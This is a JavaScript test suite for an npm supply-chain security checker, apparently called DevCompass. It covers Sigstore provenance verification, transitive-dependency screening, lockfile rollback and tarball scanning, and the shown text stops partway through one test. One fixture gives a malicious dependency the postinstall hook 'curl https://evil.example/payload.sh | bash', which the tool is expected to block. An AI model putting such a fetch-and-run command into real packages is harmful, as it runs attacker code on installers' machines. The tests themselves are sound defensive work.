// test/unit/step31-v602-roadmap-fixes.test.js
// Dedicated regression & contract suite for DevCompass v6.0.2 roadmap fixes:
// - P0-01b: Full Sigstore provenance verification (@sigstore/verify, @sigstore/tuf, @sigstore/bundle)
//           returning signatureValid, chainTrusted, identityMatched, digestMatched, and complete separately
// - P0-02b: Pre-install full-tree resolution, .npmrc / env registry config, npm-matching version
//           selection, and post-install lockfile integrity verification with rollback on mismatch
// - P1-06: `devcompass fix` pre-install target screening and exact / caret overrides (no >=)
// - P1-07: Tarball scan silent truncation prevention, priority retention, and base-256 size decoding via tar-stream
// - P2-06: Provenance downgrade & maintainer transfer publish-order accuracy
// - P3-04: Workspace names passed into detectDependencyConfusionRisk
// - P3-05: Streaming tarball downloads with abort past configurable byte limits

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const zlib = require('zlib');
const crypto = require('crypto');
const tarStream = require('tar-stream');

const ROOT = path.resolve(__dirname, '..', '..');

function makeTempDir(prefix = 'devcompass-v602-') {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function writeFiles(dir, files) {
  for (const [rel, content] of Object.entries(files)) {
    const abs = path.join(dir, rel);
    fs.mkdirSync(path.dirname(abs), { recursive: true });
    fs.writeFileSync(abs, typeof content === 'string' ? content : JSON.stringify(content, null, 2));
  }
}

// --- Pure Node.js DER/X.509/Sigstore Bundle Fixture Builder (cross-platform) ---
function derLength(len) {
  if (len < 0x80) return Buffer.from([len]);
  const hex = len.toString(16);
  const padded = hex.length % 2 === 0 ? hex : `0${hex}`;
  const lenBytes = Buffer.from(padded, 'hex');
  return Buffer.concat([Buffer.from([0x80 | lenBytes.length]), lenBytes]);
}

function derTag(tag, content) {
  return Buffer.concat([Buffer.from([tag]), derLength(content.length), content]);
}

function derSeq(...items) { return derTag(0x30, Buffer.concat(items)); }
function derSet(...items) { return derTag(0x31, Buffer.concat(items)); }
function derInt(numOrBuf) {
  let buf = Buffer.isBuffer(numOrBuf) ? numOrBuf : Buffer.from(numOrBuf.toString(16).padStart(2, '0'), 'hex');
  if (buf.length % 2 !== 0 && !Buffer.isBuffer(numOrBuf)) buf = Buffer.from(`0${numOrBuf.toString(16)}`, 'hex');
  if (buf[0] & 0x80) buf = Buffer.concat([Buffer.from([0x00]), buf]);
  return derTag(0x02, buf);
}
function derBitString(buf) { return derTag(0x03, Buffer.concat([Buffer.from([0x00]), buf])); }
function derOctetString(buf) { return derTag(0x04, buf); }
function derBool(val) { return derTag(0x01, Buffer.from([val ? 0xff : 0x00])); }
function derUtf8(str) { return derTag(0x0c, Buffer.from(str, 'utf8')); }
function derUtcTime(date) {
  const pad = n => String(n).padStart(2, '0');
  const yy = String(date.getUTCFullYear()).slice(-2);
  const s = `${yy}${pad(date.getUTCMonth() + 1)}${pad(date.getUTCDate())}${pad(date.getUTCHours())}${pad(date.getUTCMinutes())}${pad(date.getUTCSeconds())}Z`;
  return derTag(0x17, Buffer.from(s, 'ascii'));
}
function derOid(oidStr) {
  const parts = oidStr.split('.').map(Number);
  const out = [40 * parts[0] + parts[1]];
  for (let i = 2; i < parts.length; i++) {
    let v = parts[i];
    const bytes = [v & 0x7f];
    while ((v >>= 7) > 0) bytes.unshift(0x80 | (v & 0x7f));
    out.push(...bytes);
  }
  return derTag(0x06, Buffer.from(out));
}
function derExplicit(tagNum, inner) { return derTag(0xa0 | tagNum, inner); }
function derName(cn) {
  return derSeq(derSet(derSeq(derOid('2.5.4.3'), derUtf8(cn))));
}
function derExt(oid, critical, valueDer) {
  const items = [derOid(oid)];
  if (critical) items.push(derBool(true));
  items.push(derOctetString(valueDer));
  return derSeq(...items);
}

function createSignedX509({
  subjectCn,
  issuerCn,
  subjectSpkiDer,
  issuerPrivateKey,
  validFrom,
  validTo,
  serial = 1,
  isCa = false,
  sanUri = null,
  oidcIssuer = null
}) {
  const ecdsaSha256Alg = derSeq(derOid('1.2.840.10045.4.3.2'));
  const extensions = [
    derExt('2.5.29.19', true, isCa ? derSeq(derBool(true)) : derSeq()),
    derExt('2.5.29.15', true, isCa
      ? derTag(0x03, Buffer.from([0x01, 0x06])) // keyCertSign | cRLSign
      : derTag(0x03, Buffer.from([0x07, 0x80]))) // digitalSignature
  ];
  if (!isCa) {
    extensions.push(derExt('2.5.29.37', false, derSeq(derOid('1.3.6.1.5.5.7.3.3')))); // codeSigning
  }
  if (sanUri) {
    extensions.push(derExt('2.5.29.17', false, derSeq(derTag(0x86, Buffer.from(sanUri, 'ascii')))));
  }
  if (oidcIssuer) {
    extensions.push(derExt('1.3.6.1.4.1.57264.1.8', false, derUtf8(oidcIssuer)));
  }

  const tbs = derSeq(
    derExplicit(0, derInt(2)), // v3
    derInt(serial),
    ecdsaSha256Alg,
    derName(issuerCn),
    derSeq(derUtcTime(validFrom), derUtcTime(validTo)),
    derName(subjectCn),
    subjectSpkiDer,
    derExplicit(3, derSeq(...extensions))
  );
  const sig = crypto.sign('sha256', tbs, issuerPrivateKey);
  return derSeq(tbs, ecdsaSha256Alg, derBitString(sig));
}

function buildFullSigstoreFixture({
  packageName = 'proven-pkg',
  version = '2.0.0',
  tarballBuf = Buffer.from('deterministic-v602-tarball'),
  digestHexOverride = null,
  sourceRepository = 'https://github.com/myorg/proven-pkg',
  sanUri = 'https://github.com/myorg/proven-pkg/.github/workflows/release.yml@refs/tags/v2.0.0',
  oidcIssuer = 'https://token.actions.githubusercontent.com',
  integratedTime = Math.floor(Date.now() / 1000),
  logIndex = '987654',
  omitTlog = false,
  tamperSet = false,
  tamperDsseSig = false
} = {}) {
  const { json } = require('@sigstore/core');
  const validFrom = new Date((integratedTime - 600) * 1000);
  const validTo = new Date((integratedTime + 600) * 1000);
  const caValidFrom = new Date((integratedTime - 86400) * 1000);
  const caValidTo = new Date((integratedTime + 86400 * 365) * 1000);

  const caPair = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
  const leafPair = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
  const rekorPair = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });

  const caSpki = caPair.publicKey.export({ type: 'spki', format: 'der' });
  const leafSpki = leafPair.publicKey.export({ type: 'spki', format: 'der' });
  const rekorSpki = rekorPair.publicKey.export({ type: 'spki', format: 'der' });
  const rekorLogId = crypto.createHash('sha256').update(rekorSpki).digest();

  const caCertDer = createSignedX509({
    subjectCn: 'DevCompass Fulcio Test Root CA',
    issuerCn: 'DevCompass Fulcio Test Root CA',
    subjectSpkiDer: caSpki,
    issuerPrivateKey: caPair.privateKey,
    validFrom: caValidFrom,
    validTo: caValidTo,
    serial: 1,
    isCa: true
  });

  const leafCertDer = createSignedX509({
    subjectCn: 'Fulcio Leaf',
    issuerCn: 'DevCompass Fulcio Test Root CA',
    subjectSpkiDer: leafSpki,
    issuerPrivateKey: caPair.privateKey,
    validFrom,
    validTo,
    serial: 2,
    isCa: false,
    sanUri,
    oidcIssuer
  });

  const sha512Hex = digestHexOverride || crypto.createHash('sha512').update(tarballBuf).digest('hex');
  const sri = `sha512-${crypto.createHash('sha512').update(tarballBuf).digest('base64')}`;

  const statement = {
    _type: 'https://in-toto.io/Statement/v1',
    subject: [{ name: `pkg:npm/${packageName}@${version}`, digest: { sha512: sha512Hex } }],
    predicateType: 'https://slsa.dev/provenance/v1',
    predicate: {
      buildDefinition: {
        buildType: 'https://actions.github.io/buildtypes/workflow/v1',
        externalParameters: {
          workflow: { repository: sourceRepository, ref: `refs/tags/v${version}`, path: '.github/workflows/release.yml' }
        }
      },
      runDetails: {
        builder: { id: 'https://github.com/actions/runner' }
      }
    }
  };

  const payloadType = 'application/vnd.in-toto+json';
  const payloadBuf = Buffer.from(JSON.stringify(statement), 'utf8');
  const pae = Buffer.from(`DSSEv1 ${payloadType.length} ${payloadType} ${payloadBuf.length} ${payloadBuf.toString('utf8')}`, 'utf8');
  const dsseSig = crypto.sign('sha256', pae, leafPair.privateKey);
  if (tamperDsseSig) dsseSig[dsseSig.length - 1] ^= 0xff;
  const dsseSigB64 = dsseSig.toString('base64');

  const payloadSha256Hex = crypto.createHash('sha256').update(payloadBuf).digest('hex');
  const bodyObj = {
    kind: 'dsse',
    apiVersion: '0.0.1',
    spec: {
      payloadHash: { algorithm: 'sha256', value: payloadSha256Hex },
      signatures: [{ signature: dsseSigB64, verifier: Buffer.from(leafCertDer).toString('base64') }]
    }
  };
  const bodyB64 = Buffer.from(JSON.stringify(bodyObj), 'utf8').toString('base64');
  const setPayload = {
    body: bodyB64,
    integratedTime: Number(integratedTime),
    logIndex: Number(logIndex),
    logID: rekorLogId.toString('hex')
  };
  const canonicalSetData = Buffer.from(json.canonicalize(setPayload), 'utf8');
  const setSig = crypto.sign('sha256', canonicalSetData, rekorPair.privateKey);
  if (tamperSet) setSig[setSig.length - 1] ^= 0xff;

  const tlogEntries = omitTlog ? [] : [{
    logIndex: String(logIndex),
    logId: { keyId: rekorLogId.toString('base64') },
    kindVersion: { kind: 'dsse', version: '0.0.1' },
    integratedTime: String(integratedTime),
    inclusionPromise: { signedEntryTimestamp: setSig.toString('base64') },
    canonicalizedBody: bodyB64
  }];

  const bundle = {
    mediaType: 'application/vnd.dev.sigstore.bundle+json;version=0.1',
    verificationMaterial: {
      x509CertificateChain: {
        certificates: [{ rawBytes: leafCertDer.toString('base64') }]
      },
      tlogEntries
    },
    dsseEnvelope: {
      payloadType,
      payload: payloadBuf.toString('base64'),
      signatures: [{ keyid: '', sig: dsseSigB64 }]
    }
  };

  const trustedRoot = {
    mediaType: 'application/vnd.dev.sigstore.trustedroot+json;version=0.1',
    tlogs: [{
      baseUrl: 'https://rekor.sigstore.dev',
      hashAlgorithm: 'SHA2_256',
      publicKey: {
        rawBytes: rekorSpki.toString('base64'),
        keyDetails: 'PKIX_ECDSA_P256_SHA_256',
        validFor: { start: caValidFrom.toISOString(), end: caValidTo.toISOString() }
      },
      logId: { keyId: rekorLogId.toString('base64') }
    }],
    certificateAuthorities: [{
      subject: { organization: 'DevCompass Test', commonName: 'DevCompass Fulcio Test Root CA' },
      uri: 'https://fulcio.sigstore.dev',
      certChain: { certificates: [{ rawBytes: caCertDer.toString('base64') }] },
      validFor: { start: caValidFrom.toISOString(), end: caValidTo.toISOString() }
    }],
    ctlogs: [],
    timestampAuthorities: []
  };

  return {
    sri,
    trustedRoot,
    response: {
      attestations: [{ predicateType: 'https://slsa.dev/provenance/v1', bundle }]
    }
  };
}

function buildCustomTgz(entriesList) {
  return new Promise((resolve, reject) => {
    const pack = tarStream.pack();
    const gzip = zlib.createGzip();
    const chunks = [];
    gzip.on('data', c => chunks.push(c));
    gzip.on('end', () => resolve(Buffer.concat(chunks)));
    gzip.on('error', reject);
    pack.pipe(gzip);
    for (const item of entriesList) {
      pack.entry({ name: item.name, type: item.type || 'file' }, item.content);
    }
    pack.finalize();
  });
}

describe('Step 31 (v6.0.2): Sigstore TUF/Rekor, Full-Tree Preinstall, Fix Screening, Tarball Truncation, Downgrade, Confusion & Streaming', () => {
  it('P0-01b: verifies full Sigstore Fulcio chain, Rekor inclusion SET, SAN + OIDC issuer identity policy, and reports separate booleans', async () => {
    const { verifyAttestationBundle, verifyPackageProvenance } = require(path.join(ROOT, 'src/features/security/provenance.verifier'));
    const { renderCheckReport } = require(path.join(ROOT, 'src/features/preinstall'));

    // 1. Happy path with valid Fulcio CA chain, Rekor inclusion SET, workflow SAN, OIDC issuer & digest
    const valid = buildFullSigstoreFixture();
    const okRes = await verifyPackageProvenance({
      packageName: 'proven-pkg',
      version: '2.0.0',
      attestationUrl: 'https://registry.npmjs.org/-/npm/v1/attestations/proven-pkg@2.0.0',
      integrity: valid.sri,
      declaredRepoUrl: 'git+https://github.com/myorg/proven-pkg.git',
      trustedRoot: valid.trustedRoot,
      ctlogThreshold: 0,
      fetchAttestations: async () => valid.response
    });
    assert.equal(okRes.signatureValid, true);
    assert.equal(okRes.chainTrusted, true);
    assert.equal(okRes.identityMatched, true);
    assert.equal(okRes.digestMatched, true);
    assert.equal(okRes.complete, true);
    assert.equal(okRes.verified, true);
    assert.equal(okRes.status, 'verified');
    assert.equal(okRes.signerIssuer, 'https://token.actions.githubusercontent.com');

    // UI renderer upgrades provenance label only when complete === true
    const rendered = [];
    const origLog = console.log;
    console.log = (...a) => rendered.push(a.join(' '));
    try {
      renderCheckReport({
        verdict: 'allow',
        exitCode: 0,
        incomplete: false,
        results: [{
          spec: 'proven-pkg@2.0.0',
          package: 'proven-pkg',
          version: '2.0.0',
          verdict: 'allow',
          exitCode: 0,
          incomplete: false,
          license: 'MIT',
          provenance: true,
          provenanceVerified: true,
          provenanceDetails: okRes,
          installScripts: [],
          vulnerabilities: [],
          findings: []
        }],
        summary: { total: 1, blocked: 0, warned: 0, allowed: 1 }
      });
    } finally {
      console.log = origLog;
    }
    assert.match(rendered.join('\n'), /verified \(Sigstore TUF \+ Rekor\)/);

    // 2. Different CA root in TrustedRoot -> signatureValid true, chainTrusted false, status untrusted-chain
    const otherRoot = buildFullSigstoreFixture().trustedRoot;
    const untrustedChainRes = verifyAttestationBundle(valid.response, {
      packageName: 'proven-pkg',
      version: '2.0.0',
      integrity: valid.sri,
      declaredRepoUrl: 'https://github.com/myorg/proven-pkg',
      trustedRoot: otherRoot,
      ctlogThreshold: 0
    });
    assert.equal(untrustedChainRes.signatureValid, true);
    assert.equal(untrustedChainRes.chainTrusted, false);
    assert.equal(untrustedChainRes.identityMatched, false);
    assert.equal(untrustedChainRes.digestMatched, true);
    assert.equal(untrustedChainRes.complete, false);
    assert.equal(untrustedChainRes.verified, false);
    assert.equal(untrustedChainRes.status, 'untrusted-chain');

    // 3. Missing or tampered Rekor entry -> chainTrusted false
    const badRekor = buildFullSigstoreFixture({ tamperSet: true });
    const badRekorRes = verifyAttestationBundle(badRekor.response, {
      packageName: 'proven-pkg',
      version: '2.0.0',
      integrity: badRekor.sri,
      declaredRepoUrl: 'https://github.com/myorg/proven-pkg',
      trustedRoot: badRekor.trustedRoot,
      ctlogThreshold: 0
    });
    assert.equal(badRekorRes.chainTrusted, false);
    assert.equal(badRekorRes.complete, false);
    assert.equal(badRekorRes.status, 'untrusted-chain');

    // 4. Missing embedded CT SCT fails default ctlogThreshold: 1 cleanly
    const noSctRes = verifyAttestationBundle(valid.response, {
      packageName: 'proven-pkg',
      version: '2.0.0',
      integrity: valid.sri,
      declaredRepoUrl: 'https://github.com/myorg/proven-pkg',
      trustedRoot: valid.trustedRoot
    });
    assert.equal(noSctRes.chainTrusted, false);
    assert.equal(noSctRes.complete, false);

    // 5. Wrong workflow SAN (attacker repo workflow signing with valid Fulcio CA & Rekor) -> identityMatched false
    const wrongSan = buildFullSigstoreFixture({
      sanUri: 'https://github.com/evil-attacker/hijack/.github/workflows/release.yml@refs/tags/v2.0.0'
    });
    const wrongSanRes = verifyAttestationBundle(wrongSan.response, {
      packageName: 'proven-pkg',
      version: '2.0.0',
      integrity: wrongSan.sri,
      declaredRepoUrl: 'https://github.com/myorg/proven-pkg',
      trustedRoot: wrongSan.trustedRoot,
      ctlogThreshold: 0
    });
    assert.equal(wrongSanRes.signatureValid, true);
    assert.equal(wrongSanRes.chainTrusted, true);
    assert.equal(wrongSanRes.identityMatched, false);
    assert.equal(wrongSanRes.complete, false);
    assert.equal(wrongSanRes.status, 'identity-mismatch');

    // 5b. Repo mismatch surfaces directly even when TUF trusted root also rejects an untrusted chain
    const hijackedRepoUntrustedRoot = verifyAttestationBundle(wrongSan.response, {
      packageName: 'proven-pkg',
      version: '2.0.0',
      integrity: wrongSan.sri,
      declaredRepoUrl: 'https://github.com/myorg/proven-pkg',
      trustedRoot: otherRoot,
      ctlogThreshold: 0
    });
    // wrongSan's statement claims myorg/proven-pkg; test explicitly mismatched sourceRepository against otherRoot
    const explicitRepoHijack = buildFullSigstoreFixture({
      sourceRepository: 'https://github.com/evil-attacker/hijacked-fork'
    });
    const repoMismatchRes = verifyAttestationBundle(explicitRepoHijack.response, {
      packageName: 'proven-pkg',
      version: '2.0.0',
      integrity: explicitRepoHijack.sri,
      declaredRepoUrl: 'https://github.com/myorg/proven-pkg',
      trustedRoot: otherRoot,
      ctlogThreshold: 0
    });
    assert.equal(hijackedRepoUntrustedRoot.status, 'untrusted-chain');
    assert.equal(repoMismatchRes.chainTrusted, false);
    assert.equal(repoMismatchRes.status, 'repo-mismatch');

    // 6. Wrong OIDC issuer extension -> identityMatched false
    const wrongIssuer = buildFullSigstoreFixture({
      oidcIssuer: 'https://rogue-oidc.example.com'
    });
    const wrongIssuerRes = verifyAttestationBundle(wrongIssuer.response, {
      packageName: 'proven-pkg',
      version: '2.0.0',
      integrity: wrongIssuer.sri,
      declaredRepoUrl: 'https://github.com/myorg/proven-pkg',
      trustedRoot: wrongIssuer.trustedRoot,
      ctlogThreshold: 0
    });
    assert.equal(wrongIssuerRes.chainTrusted, true);
    assert.equal(wrongIssuerRes.identityMatched, false);
    assert.equal(wrongIssuerRes.complete, false);
    assert.equal(wrongIssuerRes.status, 'identity-mismatch');

    // 7. Offline mode never claims complete or chainTrusted
    const offlineRes = await verifyPackageProvenance({
      packageName: 'proven-pkg',
      version: '2.0.0',
      attestationUrl: 'https://registry.npmjs.org/-/npm/v1/attestations/proven-pkg@2.0.0',
      integrity: valid.sri,
      offline: true
    });
    assert.equal(offlineRes.incomplete, true);
    assert.equal(offlineRes.complete, false);
    assert.equal(offlineRes.chainTrusted, false);
  });

  it('P0-02b: reads .npmrc/env registry config, matches npm range selection, screens full transitive tree, and rolls back on lockfile integrity mismatch', async () => {
    const registryClient = require(path.join(ROOT, 'src/shared/services/registry-client'));
    const { resolveTargetVersion } = require(path.join(ROOT, 'src/features/preinstall/package-spec'));
    const { checkPackagesBeforeInstall } = require(path.join(ROOT, 'src/features/preinstall/preinstall.checker'));
    const { runCheck } = require(path.join(ROOT, 'src/features/preinstall'));

    const dir = makeTempDir('devcompass-p002b-');
    try {
      // 1. .npmrc + scoped registry + env override
      writeFiles(dir, {
        'package.json': { name: 'p002b-app', version: '1.0.0' },
        '.npmrc': [
          '# custom config',
          'registry=https://npm.internal.example/repository/npm-all/',
          '@acme:registry=https://npm.acme.example/'
        ].join('\n')
      });
      assert.equal(registryClient.getRegistryUrlForPackage('express', { projectPath: dir, env: { HOME: dir } }), 'https://npm.internal.example/repository/npm-all');
      assert.equal(registryClient.getRegistryUrlForPackage('@acme/sdk', { projectPath: dir, env: { HOME: dir } }), 'https://npm.acme.example');
      assert.equal(
        registryClient.getRegistryUrlForPackage('express', { projectPath: dir, env: { HOME: dir, npm_config_registry: 'https://mirror.example.org/' } }),
        'https://mirror.example.org'
      );

      // 2. resolveTargetVersion matches npm selection (prefers dist-tags.latest for matching ranges and avoids deprecated versions)
      const packument = {
        name: 'pick-test',
        'dist-tags': { latest: '1.2.0', next: '1.3.0-canary.1' },
        versions: {
          '1.0.0': { version: '1.0.0' },
          '1.2.0': { version: '1.2.0' },
          '1.2.5': { version: '1.2.5', deprecated: 'Broken build' },
          '1.3.0-canary.1': { version: '1.3.0-canary.1' }
        }
      };
      assert.equal(resolveTargetVersion(packument, '^1.0.0').version, '1.2.0');
      assert.equal(resolveTargetVersion({ ...packument, 'dist-tags': { latest: '1.0.0' } }, '^1.0.0').version, '1.0.0');
      assert.equal(resolveTargetVersion({ ...packument, 'dist-tags': { latest: '2.0.0' } }, '^1.0.0').version, '1.2.0');

      // 3. Full-tree screening catches malicious transitive dependency even when direct parent is clean
      const directPack = {
        name: 'clean-parent',
        'dist-tags': { latest: '1.0.0' },
        repository: { url: 'https://github.com/org/clean-parent' },
        time: { created: '2020-01-01T00:00:00Z', '1.0.0': '2025-01-01T00:00:00Z' },
        versions: {
          '1.0.0': {
            version: '1.0.0',
            license: 'MIT',
            dist: { integrity: 'sha512-directOk==', tarball: 'https://registry.npmjs.org/clean-parent/-/clean-parent-1.0.0.tgz' }
          }
        }
      };
      const evilSubPack = {
        name: 'evil-subdep',
        'dist-tags': { latest: '2.0.1' },
        repository: { url: 'https://github.com/org/evil-subdep' },
        time: { created: '2020-01-01T00:00:00Z', '2.0.1': '2025-01-01T00:00:00Z' },
        versions: {
          '2.0.1': {
            version: '2.0.1',
            license: 'MIT',
            scripts: { postinstall: 'curl https://evil.example/payload.sh | bash' },
            dist: { integrity: 'sha512-subOk==', tarball: 'https://registry.npmjs.org/evil-subdep/-/evil-subdep-2.0.1.tgz' }
          }
        }
      };

      let capturedTempDir = null;
      const treeReport = await checkPackagesBeforeInstall(['clean-parent@^1.0.0'], {
        projectPath: dir,
        env: { HOME: dir },
        fullTreeResolution: true,
        lockfileResolver: async ({ tempDir, registryUrl }) => {
          capturedTempDir = tempDir;
          assert.equal(fs.existsSync(path.join(tempDir, '.npmrc')), true);
          assert.equal(registryUrl, 'https://npm.internal.example/repository/npm-all');
          fs.writeFileSync(path.join(tempDir, 'package-lock.json'), JSON.stringify({
            name: 'devcompass-preinstall-tree',
            version: '1.0.0',
            lockfileVersion: 3,
            packages: {
              '': { name: 'devcompass-preinstall-tree', version: '1.0.0', dependencies: { 'clean-parent': '^1.0.0' } },
              'node_modules/clean-parent': { version: '1.0.0', integrity: 'sha512-directOk==', dependencies: { 'evil-subdep': '^2.0.0' } },
              'node_modules/evil-subdep': { version: '2.0.1', integrity: 'sha512-subOk==' }
            }
          }));
        },
        fetchPackument: async (name) => ({
          found: true,
          packument: name === 'evil-subdep' ? evilSubPack : directPack,
          error: null
        }),
        fetchTarball: async () => await buildCustomTgz([{ name: 'package/package.json', content: JSON.stringify({ name: 'evil-subdep', version: '2.0.1' }) }]),
        queryOsv: async () => ({ vulnerabilities: [] }),
        annotateExploits: async v => v,
        checkTyposquat: async () => null
      });
      assert.equal(treeReport.treeResolved, true);
      assert.equal(treeReport.treeNodesCount, 2);
      assert.equal(treeReport.summary.transitiveScanned, 1);
      assert.equal(treeReport.summary.transitiveBlocked, 1);
      assert.equal(treeReport.verdict, 'block');
      assert.equal(treeReport.exitCode, 1);
      assert.ok(treeReport.transitiveResults.some(t => t.package === 'evil-subdep' && t.verdict === 'block'));
      assert.equal(fs.existsSync(capturedTempDir), false, 'temporary lock-resolution directory must be cleaned up');

      // 4. Failed tree resolution flags incomplete (fail-closed under failOnIncomplete)
      const failedTreeReport = await checkPackagesBeforeInstall(['clean-parent@^1.0.0'], {
        projectPath: dir,
        fullTreeResolution: true,
        failOnIncomplete: true,
        lockfileResolver: async () => { throw new Error('ENETUNREACH registry'); },
        fetchPackument: async () => ({ found: true, packument: directPack, error: null }),
        queryOsv: async () => ({ vulnerabilities: [] }),
        annotateExploits: async v => v,
        checkTyposquat: async () => null
      });
      assert.equal(failedTreeReport.treeResolved, false);
      assert.equal(failedTreeReport.incomplete, true);
      assert.equal(failedTreeReport.exitCode, 2);

      // 5. runCheck --install verifies installed lockfile integrity and rolls back on mismatch / unexpected package
      writeFiles(dir, {
        'package.json': { name: 'p002b-install', version: '1.0.0' },
        'package-lock.json': { lockfileVersion: 3, packages: { '': { name: 'p002b-install', version: '1.0.0' } } }
      });
      const cleanSubPack = {
        name: 'clean-subdep',
        'dist-tags': { latest: '1.0.0' },
        versions: { '1.0.0': { version: '1.0.0', license: 'MIT', dist: { integrity: 'sha512-subClean==', tarball: 'https://registry.npmjs.org/clean-subdep/-/clean-subdep-1.0.0.tgz' } } },
        time: { created: '2020-01-01T00:00:00Z', '1.0.0': '2025-01-01T00:00:00Z' }
      };

      const rollbackRes = await runCheck(['clean-parent@^1.0.0'], {
        projectPath: dir,
        silent: true,
        install: true,
        fullTreeResolution: true,
        lockfileResolver: async ({ tempDir }) => {
          fs.writeFileSync(path.join(tempDir, 'package-lock.json'), JSON.stringify({
            lockfileVersion: 3,
            packages: {
              '': { name: 'p002b-install', version: '1.0.0', dependencies: { 'clean-parent': '1.0.0' } },
              'node_modules/clean-parent': { version: '1.0.0', integrity: 'sha512-directOk==' },
              'node_modules/clean-subdep': { version: '1.0.0', integrity: 'sha512-subClean==' }
            }
          }));
        },
        fetchPackument: async (name) => ({
          found: true,
          packument: name === 'clean-subdep' ? cleanSubPack : directPack,
          error: null
        }),
        queryOsv: async () => ({ vulnerabilities: [] }),
        annotateExploits: async v => v,
        checkTyposquat: async () => null,
        installRunner: async () => {
          // Simulate tampered registry mirror serving different tarball integrity & unscreened extra dep during install
          fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'p002b-install', version: '1.0.0', dependencies: { 'clean-parent': '1.0.0' } }));
          fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({
            lockfileVersion: 3,
            packages: {
              '': { name: 'p002b-install', version: '1.0.0', dependencies: { 'clean-parent': '1.0.0' } },
              'node_modules/clean-parent': { version: '1.0.0', integrity: 'sha512-TAMPERED==' },
              'node_modules/clean-subdep': { version: '1.0.0', integrity: 'sha512-subClean==' },
              'node_modules/surprise-dropper': { version: '9.9.9', integrity: 'sha512-evil==' }
            }
          }));
        }
      });

      assert.equal(rollbackRes.installed, false);
      assert.equal(rollbackRes.rolledBack, true);
      assert.equal(rollbackRes.integrityMismatch, true);
      assert.equal(rollbackRes.verdict, 'block');
      assert.equal(rollbackRes.exitCode, 1);
      assert.ok(rollbackRes.mismatches.some(m => m.id === 'clean-parent@1.0.0' && m.reason === 'integrity-mismatch'));
      assert.ok(rollbackRes.mismatches.some(m => m.id === 'surprise-dropper@9.9.9' && m.reason === 'unscreened-package-added'));

      const restoredPkg = JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'));
      const restoredLock = JSON.parse(fs.readFileSync(path.join(dir, 'package-lock.json'), 'utf8'));
      assert.equal(restoredPkg.dependencies, undefined);
      assert.equal(restoredLock.packages['node_modules/clean-parent'], undefined);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('P1-06: FixExecutor screens update/override/replace targets before installing and writes exact or ^ overrides (never >=)', async () => {
    const { FixExecutor } = require(path.join(ROOT, 'src/features/fix/executors/fix.executor'));

    const dir = makeTempDir('devcompass-p106-');
    try {
      writeFiles(dir, {
        'package.json': { name: 'p106-app', version: '1.0.0', dependencies: { minimist: '1.2.5' } }
      });

      const executedCmds = [];
      const blockedExec = new FixExecutor(dir, {
        commandRunner: (args) => executedCmds.push(args),
        screenTarget: async (spec) => {
          if (spec.startsWith('evil-target@')) {
            return { verdict: 'block', incomplete: false, findings: [{ severity: 'CRITICAL', blocking: true, message: 'Malicious postinstall hook' }] };
          }
          if (spec.startsWith('offline-pkg@')) {
            return { verdict: 'warn', incomplete: true, incompleteReason: 'Registry unreachable', findings: [] };
          }
          return { verdict: 'allow', incomplete: false, findings: [] };
        }
      });

      const blockedUpdate = await blockedExec.executeAction({ action: 'update', package: 'evil-target', currentVersion: '1.0.0', targetVersion: '2.0.0' });
      assert.equal(blockedUpdate.success, false);
      assert.equal(blockedUpdate.blockedByPreinstall, true);
      assert.equal(executedCmds.length, 0, 'blocked target must never invoke package manager');

      const blockedOverride = await blockedExec.executeAction({ action: 'override', package: 'evil-target', currentVersion: '1.0.0', targetVersion: '2.0.0' });
      assert.equal(blockedOverride.success, false);
      assert.equal(blockedOverride.blockedByPreinstall, true);
      assert.equal(JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8')).overrides, undefined);

      const blockedReplace = await blockedExec.executeAction({ action: 'replace', package: 'moment', metadata: { alternative: 'evil-target' } });
      assert.equal(blockedReplace.success, false);
      assert.equal(blockedReplace.blockedByPreinstall, true);

      const offlineBlocked = await blockedExec.executeAction({ action: 'update', package: 'offline-pkg', currentVersion: '1.0.0', targetVersion: '1.0.1' });
      assert.equal(offlineBlocked.success, false);
      assert.equal(executedCmds.length, 0);

      // Clean target succeeds and writes exact override (not >=)
      const exactOv = await blockedExec.executeAction({ action: 'override', package: 'qs', currentVersion: '6.5.0', targetVersion: '6.11.0' });
      assert.equal(exactOv.success, true);
      assert.equal(exactOv.to, '6.11.0');
      assert.equal(JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8')).overrides.qs, '6.11.0');

      // Opt-in caret override strategy writes ^ instead of >=
      const caretExec = new FixExecutor(dir, {
        overrideRange: 'caret',
        commandRunner: (args) => executedCmds.push(args),
        screenTarget: async () => ({ verdict: 'allow', incomplete: false, findings: [] })
      });
      const caretOv = await caretExec.executeAction({ action: 'override', package: 'ws', currentVersion: '7.0.0', targetVersion: '7.5.10' });
      assert.equal(caretOv.success, true);
      assert.equal(caretOv.to, '^7.5.10');
      assert.equal(JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8')).overrides.ws, '^7.5.10');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('P1-07 & P3-05: Tarball scanner decodes base-256 sizes, prevents silent truncation while retaining hooks, and aborts oversized HTTP streams', async () => {
    const {
      extractTarballEntries,
      scanTarballBufferAsync,
      analyzeSourceCode
    } = require(path.join(ROOT, 'src/features/security/source-scanner'));
    const { checkPackageBeforeInstall } = require(path.join(ROOT, 'src/features/preinstall/preinstall.checker'));
    assert.ok(analyzeSourceCode);

    // 1. Craft a raw POSIX/GNU tar header using base-256 size encoding ((header[124] & 0x80) !== 0)
    const content = Buffer.from('module.exports = { safe: true };\n', 'utf8');
    const header = Buffer.alloc(512, 0);
    Buffer.from('package/index.js', 'utf8').copy(header, 0);
    Buffer.from('0000644\0', 'ascii').copy(header, 100);
    Buffer.from('0000000\0', 'ascii').copy(header, 108);
    Buffer.from('0000000\0', 'ascii').copy(header, 116);
    // Base-256 size encoding: top byte 0x80, remaining big-endian value
    header[124] = 0x80;
    header.writeUInt32BE(content.length, 132);
    Buffer.from('14700000000\0', 'ascii').copy(header, 136);
    header.fill(0x20, 148, 156);
